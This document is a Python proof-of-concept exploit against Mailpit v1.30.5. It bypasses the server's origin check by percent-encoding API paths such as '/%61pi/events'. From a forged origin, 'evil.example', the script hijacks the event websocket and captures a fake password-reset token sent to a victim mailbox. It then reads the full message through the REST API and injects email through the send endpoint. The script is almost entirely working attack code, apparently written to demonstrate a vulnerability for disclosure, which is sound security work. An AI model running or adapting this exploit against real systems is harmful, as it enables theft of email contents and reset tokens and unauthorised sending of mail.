#!/usr/bin/env python3
"""Mailpit v1.30.5: cross-origin CORS/CSWSH check bypass via percent-encoded API path.

middleWareFunc only applies the Origin check when r.RequestURI starts with
"<webroot>api/". The ServeMux routes on the *decoded* path, so "/%61pi/events"
reaches the websocket handler (and "/%61pi/v1/..." the REST handlers) while the
Origin check is skipped. Websocket CheckOrigin always returns true, relying on
that middleware check (the CVE-2026-22689 / GHSA-524m-q5m7-79mm fix).
"""
import base64, json, os, smtplib, socket, sys, time, urllib.request, urllib.error
from urllib.parse import urlparse

EVIL = "http://evil.example"

def fail(msg):
    print("FAIL:", msg); sys.exit(1)

def http(method, url, origin=None, body=None, ctype=None):
    req = urllib.request.Request(url, data=body, method=method)
    if origin: req.add_header("Origin", origin)
    if ctype: req.add_header("Content-Type", ctype)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def ws_open(host, port, path, origin):
    s = socket.create_connection((host, port), timeout=10)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\nUpgrade: websocket\r\n"
           f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
           f"Sec-WebSocket-Version: 13\r\nOrigin: {origin}\r\n\r\n")
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        d = s.recv(4096)
        if not d: break
        buf += d
    head, _, rest = buf.partition(b"\r\n\r\n")
    status = int(head.split(b" ")[1]) if head.startswith(b"HTTP/") else 0
    return s, status, rest

def ws_frames(s, rest, deadline):
    buf = rest
    def need(n):
        nonlocal buf
        while len(buf) < n:
            s.settimeout(max(0.1, deadline - time.time()))
            d = s.recv(65536)
            if not d: raise EOFError
            buf += d
    while time.time() < deadline:
        try:
            need(2)
            op, ln = buf[0] & 0x0f, buf[1] & 0x7f
            off = 2
            if ln == 126: need(4); ln = int.from_bytes(buf[2:4], "big"); off = 4
            elif ln == 127: need(10); ln = int.from_bytes(buf[2:10], "big"); off = 10
            need(off + ln)
            payload, buf = buf[off:off+ln], buf[off+ln:]
            if op == 1: yield payload.decode("utf-8", "replace")
            elif op == 8: return
        except (socket.timeout, EOFError):
            return

def main():
    if len(sys.argv) != 2: fail("usage: proof.py http://127.0.0.1:8025")
    base = sys.argv[1].rstrip("/")
    u = urlparse(base); host, port = u.hostname, u.port or 80
    smtp_port = 1025
    secret = "SECRET-RESET-TOKEN-" + base64.b16encode(os.urandom(6)).decode()

    # --- Controls: the CORS rule normally holds for a foreign origin ---
    st, _ = http("GET", base + "/api/v1/messages", origin=EVIL)
    print(f"[control] GET /api/v1/messages Origin={EVIL} -> {st}")
    if st != 403: fail("control: REST API not blocked for foreign origin")
    s0, st, _ = ws_open(host, port, "/api/events", EVIL); s0.close()
    print(f"[control] WS /api/events Origin={EVIL} -> {st}")
    if st != 403: fail("control: websocket not blocked for foreign origin (CSWSH fix absent?)")
    st, _ = http("POST", base + "/api/v1/send", origin=EVIL, ctype="text/plain",
                 body=json.dumps({"From": {"Email": "a@b.c"}, "To": [{"Email": "x@y.z"}], "Subject": "ctl", "Text": "ctl"}).encode())
    print(f"[control] POST /api/v1/send Origin={EVIL} -> {st}")
    if st != 403: fail("control: send API not blocked for foreign origin")

    # --- Gap 1: cross-site websocket hijack via /%61pi/events ---
    s, st, rest = ws_open(host, port, "/%61pi/events", EVIL)
    print(f"[gap] WS /%61pi/events Origin={EVIL} -> {st}")
    if st != 101: fail("websocket bypass not accepted")
    # victim receives an email (via SMTP, as an app under test would send it)
    msg = (f"From: app@example.com\r\nTo: victim@example.com\r\nSubject: {secret}\r\n\r\n"
           f"Your reset link: https://example.com/reset?t={secret}\r\n")
    with smtplib.SMTP(host, smtp_port, timeout=10) as sm:
        sm.sendmail("app@example.com", ["victim@example.com"], msg)
    leaked = None
    for frame in ws_frames(s, rest, time.time() + 10):
        for line in frame.split("\n"):
            try: ev = json.loads(line)
            except ValueError: continue
            if ev.get("Type") == "new" and secret in json.dumps(ev):
                leaked = ev; break
        if leaked: break
    s.close()
    if not leaked: fail("did not receive new-message event over bypassed websocket")
    d = leaked["Data"]
    print(f"[gap] foreign-origin websocket received new message: ID={d.get('ID')} Subject={d.get('Subject')!r} Snippet={d.get('Snippet')!r}")

    # --- Gap 2: REST API with foreign origin via /%61pi/v1/... ---
    st, body = http("GET", base + f"/%61pi/v1/message/{d['ID']}", origin=EVIL)
    print(f"[gap] GET /%61pi/v1/message/{{id}} Origin={EVIL} -> {st}")
    if st != 200 or secret.encode() not in body: fail("REST read bypass failed")
    st, body = http("POST", base + "/%61pi/v1/send", origin=EVIL, ctype="text/plain",
                    body=json.dumps({"From": {"Email": "attacker@evil.example"}, "To": [{"Email": "victim@example.com"}],
                                     "Subject": "injected-by-foreign-origin", "Text": "x"}).encode())
    print(f"[gap] POST /%61pi/v1/send (text/plain, simple request) Origin={EVIL} -> {st} {body[:80]!r}")
    if st != 200: fail("send bypass failed")

    print("PROOF: OK")
    sys.exit(0)

main()
